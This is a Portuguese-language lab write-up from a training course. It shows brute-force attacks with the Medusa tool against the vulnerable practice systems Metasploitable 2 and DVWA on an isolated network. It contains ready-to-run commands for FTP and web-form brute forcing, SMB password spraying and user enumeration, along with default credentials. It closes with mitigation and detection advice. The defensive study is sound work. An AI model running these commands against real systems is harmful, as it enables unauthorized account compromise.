# 🔐 Ataques de Força Bruta com Medusa em Ambiente Controlado

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)**, demonstrando ataques de força bruta com **Kali Linux** e a ferramenta **Medusa** contra ambientes deliberadamente vulneráveis (**Metasploitable 2** e **DVWA**), seguido das respectivas **medidas de mitigação**.

O objetivo não é "invadir por invadir", mas **entender como o ataque funciona por dentro** — pré-requisito para quem vai atuar defendendo redes (SOC, Blue Team) e precisa reconhecer esses padrões nos logs.

---

## ⚠️ Aviso Legal e Ético

> Todo o conteúdo deste repositório foi executado em um **laboratório isolado**, em **rede host-only** (sem acesso à internet ou à rede real), usando máquinas virtuais **de minha propriedade**, criadas especificamente para treino de segurança.
>
> Executar ataques de força bruta, enumeração ou qualquer teste de intrusão contra sistemas de terceiros **sem autorização formal por escrito é crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Art. 154-A do Código Penal).
>
> Use este conhecimento **apenas** para fins educacionais e defensivos.

---

## 🎯 Objetivos de Aprendizagem

- [x] Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB)
- [x] Utilizar Kali Linux e Medusa para auditoria em ambiente controlado
- [x] Documentar processos técnicos de forma clara e estruturada
- [x] Reconhecer vulnerabilidades comuns e propor mitigações
- [x] Usar o GitHub como portfólio técnico

---

## 🧰 O que é o Medusa?

O **Medusa** é uma ferramenta de *brute-force* paralela e modular, já incluída no Kali Linux. A ideia é simples: testar automaticamente muitas combinações de usuário/senha contra um serviço de autenticação até encontrar uma válida.

Parâmetros principais usados neste projeto:

| Parâmetro | Significado                                                        |
|-----------|-------------------------------------------------------------------|
| `-h`      | Host alvo (IP único)                                              |
| `-H`      | Arquivo com lista de hosts                                        |
| `-u`      | Usuário único                                                     |
| `-U`      | Arquivo (wordlist) de usuários                                    |
| `-p`      | Senha única                                                       |
| `-P`      | Arquivo (wordlist) de senhas                                     |
| `-M`      | Módulo do serviço (`ftp`, `web-form`, `smbnt`, `ssh`, ...)       |
| `-t`      | Nº de logins simultâneos (threads) — use valores baixos (1–4)    |
| `-f`      | Para no primeiro par válido encontrado por host                  |
| `-n`      | Porta customizada (se o serviço não estiver na porta padrão)     |

Ver todos os módulos disponíveis: `medusa -d`

---

## 🖧 Arquitetura do Laboratório

```
          Rede Host-Only (VirtualBox) — ISOLADA
          vboxnet0 — 192.168.56.0/24
      ┌──────────────────────────────────────────┐
      │                                            │
┌─────┴───────────┐                     ┌──────────┴──────────┐
│  KALI LINUX     │                     │  METASPLOITABLE 2   │
│  (Atacante)     │  ───── ataques ───▶ │  (Alvo vulnerável)  │
│  192.168.56.102 │                     │  192.168.56.101     │
│                 │                     │  • FTP (21)         │
│  • medusa       │                     │  • DVWA (80)        │
│  • enum4linux   │                     │  • Samba (139/445)  │
│  • nmap         │                     │                     │
└─────────────────┘                     └─────────────────────┘
```

> Os IPs acima são exemplos — **substitua pelos IPs reais** das suas VMs.

---

## 🛠️ 1. Configuração do Ambiente

### 1.1. Software necessário
- [VirtualBox](https://www.virtualbox.org/)
- [Kali Linux (imagem pré-pronta para VirtualBox)](https://www.kali.org/get-kali/#kali-virtual-machines)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/) (já traz FTP, Samba e o DVWA embutido)

### 1.2. Configurar a rede isolada (host-only)

Em cada VM: **Configurações → Rede → Adaptador 1 → Conectado a: _Placa somente de hospedeiro (Host-Only)_** e selecione a mesma rede (ex.: `vboxnet0`).

> **Por que host-only?** Garante que o Metasploitable 2 (que é cheio de falhas) **nunca** fique exposto à internet. As VMs só enxergam uma à outra e o seu host.

### 1.3. Credenciais e descoberta de IPs

- **Metasploitable 2**: login padrão `msfadmin` / `msfadmin`
- Descubra os IPs:
  - No Kali: `ip a`
  - No Metasploitable: `ifconfig`

### 1.4. Validar conectividade e mapear o alvo

```bash
# A partir do Kali, confirme que o alvo responde:
ping -c 3 192.168.56.101

# Mapeie os serviços abertos:
nmap -sV 192.168.56.101
```

Saída esperada (resumida):

```
21/tcp    open  ftp         vsftpd 2.3.4
80/tcp    open  http        Apache httpd 2.2.8  (DVWA)
139/tcp   open  netbios-ssn Samba smbd 3.X
445/tcp   open  netbios-ssn Samba smbd 3.X
```

📸 *Evidência: `images/04-nmap.png`*

---

## 💥 2. Cenário 1 — Força Bruta em FTP

O serviço **vsftpd** do Metasploitable aceita login por usuário/senha na porta 21 — alvo clássico de força bruta.

### Comando

```bash
medusa -h 192.168.56.101 -U ~/lab/wordlists/usuarios.txt -P ~/lab/wordlists/senhas.txt -M ftp -t 4 -f
```

### O que acontece
O Medusa combina cada usuário da lista com cada senha e tenta autenticar no FTP. Ao encontrar um par válido, marca como `[SUCCESS]`.

### Resultado esperado

```
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso

```bash
ftp 192.168.56.101
# Name: msfadmin
# Password: msfadmin
# 230 Login successful.
ftp> ls
ftp> bye
```

📸 *Evidências: `images/05-ftp-medusa.png`, `images/06-ftp-login.png`*

---

## 💥 3. Cenário 2 — Formulário Web (DVWA)

O **DVWA** (Damn Vulnerable Web Application) tem uma página dedicada a treino de força bruta. Aqui o ataque é contra um **formulário HTML de login**, não um serviço de rede — por isso usamos o módulo `web-form`.

### Por que `-M web-form` e não `-M http`?

É um ponto que confunde bastante. O Medusa tem módulos diferentes para tipos diferentes de autenticação na web:

| Módulo         | Para que serve                                                                 |
|----------------|--------------------------------------------------------------------------------|
| `-M http`      | **Autenticação HTTP Basic/Digest** — aquele popup nativo do navegador pedindo usuário/senha; o servidor responde com `401 Unauthorized` e o cabeçalho `WWW-Authenticate`. |
| `-M web-form`  | **Formulário HTML de login** — campos `username`/`password` dentro de um `<form>`, enviados via GET/POST e processados pela própria aplicação. |

O DVWA usa um **formulário HTML** (não HTTP Basic), então o módulo correto é o `web-form`. Se usássemos `-M http`, o ataque falharia, porque não existe nenhum desafio de autenticação HTTP Basic para o Medusa responder — a validação acontece dentro da aplicação PHP, lendo os campos do formulário.

### 3.1. Preparação (login inicial no DVWA)
1. Acesse `http://192.168.56.101/dvwa/` → login `admin` / `password`.
2. Em **DVWA Security**, deixe o nível em **Low** (para o laboratório).
3. A página de treino fica em: `http://192.168.56.101/dvwa/vulnerabilities/brute/`

### 3.2. Captura do cookie de sessão
O formulário do DVWA exige um cookie de sessão. Pegue o seu:
- No navegador: **F12 → Application/Armazenamento → Cookies** → copie `PHPSESSID` e `security`.

### 3.3. Comando (módulo web-form)

```bash
medusa -h 192.168.56.101 -U ~/lab/wordlists/usuarios.txt -P ~/lab/wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=COLE_SEU_PHPSESSID_AQUI"
```

> **Entendendo a lógica:** o Meduso envia cada combinação pelo formulário; se a resposta **não contém** a frase de erro (`DENY-SIGNAL`), significa que a credencial funcionou.

### Resultado esperado

```
ACCOUNT CHECK: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```

📸 *Evidência: `images/07-dvwa-medusa.png`*

---

## 💥 4. Cenário 3 — Password Spraying em SMB + Enumeração

### 4.1. Enumeração de usuários
Antes de atacar, descobrimos **quem existe** no servidor Samba:

```bash
enum4linux -U 192.168.56.101
```

Isso lista contas reais (ex.: `msfadmin`, `user`, `service`, `postgres`, ...), que alimentam nossa `wordlists/usuarios.txt`.

📸 *Evidência: `images/08-smb-enum4linux.png`*

### 4.2. Password Spraying
Diferença importante:

| Técnica             | Lógica                                      | Risco de bloqueio |
|---------------------|---------------------------------------------|-------------------|
| **Força bruta**     | muitas senhas contra **1 usuário**          | Alto (trava a conta) |
| **Password spraying** | **1 senha** contra **muitos usuários**    | Baixo (dilui as tentativas) |

O *spraying* é mais furtivo justamente por respeitar o limite de tentativas de cada conta.

```bash
# Testa UMA senha comum contra TODA a lista de usuários:
medusa -h 192.168.56.101 -U ~/lab/wordlists/usuarios.txt -p "msfadmin" -M smbnt -t 1
```

### Resultado esperado

```
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

📸 *Evidência: `images/09-smb-spray.png`*

---

## 📊 5. Wordlists

As listas em `wordlists/` são **didáticas e curtas** de propósito (execução rápida no lab). No mundo real usam-se listas enormes, como as que já vêm no Kali:

```bash
# Localização das wordlists famosas no Kali:
ls /usr/share/wordlists/
gunzip /usr/share/wordlists/rockyou.txt.gz   # a clássica rockyou (14M senhas)
```

| Arquivo                 | Conteúdo                              |
|-------------------------|---------------------------------------|
| `wordlists/usuarios.txt`| Usuários prováveis / enumerados       |
| `wordlists/senhas.txt`  | Senhas fracas e comuns                |

---

## 🛡️ 6. Medidas de Mitigação

Esta é a parte que mais importa para a defesa. Como **impedir** cada um desses ataques:

### Contra força bruta (geral)
- **Políticas de senha forte**: mínimo 12+ caracteres, com complexidade — inviabiliza wordlists.
- **Bloqueio de conta / rate limiting**: travar a conta (ou atrasar) após N tentativas falhas (ex.: `fail2ban`, que bane o IP após X falhas).
- **MFA (autenticação multifator)**: mesmo com a senha certa, o atacante não entra sem o segundo fator. É a defesa mais eficaz.
- **Monitoramento e alertas (SOC!)**: detectar rajadas de logins falhos nos logs (ex.: muitas entradas `530 Login incorrect` no FTP, ou `4625` no Windows) e disparar alerta no SIEM.

### Específicas por serviço

| Serviço | Mitigação                                                                 |
|---------|---------------------------------------------------------------------------|
| **FTP** | Substituir por **SFTP/FTPS** (criptografado); desabilitar login anônimo; autenticação por chave. |
| **Web (DVWA)** | **CAPTCHA** após falhas; token anti-CSRF; `rate limiting` por IP; WAF; lockout progressivo. |
| **SMB** | Desabilitar SMBv1; aplicar lockout de conta via GPO; restringir SMB por firewall; **nunca** expor 445 à internet. |

### Do lado do SOC (detecção)
Um analista deve criar regras que acusem:
- Alto volume de autenticações falhas de um mesmo IP em pouco tempo.
- Muitos usuários diferentes falhando com a **mesma senha** (assinatura de *password spraying*).
- Logins fora do horário/geolocalização habituais.

---

## ✅ 7. Conclusão e Aprendizados

Este laboratório mostrou, na prática, o quão **triviais** são ataques de força bruta contra serviços com senhas fracas e sem proteção — minutos foram suficientes para comprometer FTP, uma aplicação web e o SMB.

O aprendizado central para a defesa: **senha forte + MFA + rate limiting + monitoramento** transformam um ataque de "minutos" em algo inviável. E, para o SOC, reconhecer a *assinatura* de cada técnica nos logs é o que permite responder antes do comprometimento.

---

## 📁 Estrutura do Repositório

```
medusa-bruteforce-lab/
├── README.md              # Esta documentação
├── .gitignore
├── wordlists/
│   ├── usuarios.txt       # Lista de usuários
│   └── senhas.txt         # Lista de senhas fracas
└── images/                # Capturas de tela das evidências (prints dos ataques)
```

---

## 📚 Referências

- [Documentação do Medusa (JoMo-Kun / foofus)](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Kali Linux Tools — Medusa](https://www.kali.org/tools/medusa/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — Documentação Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)

---

> Projeto desenvolvido como parte dos estudos em Segurança da Informação / SOC.
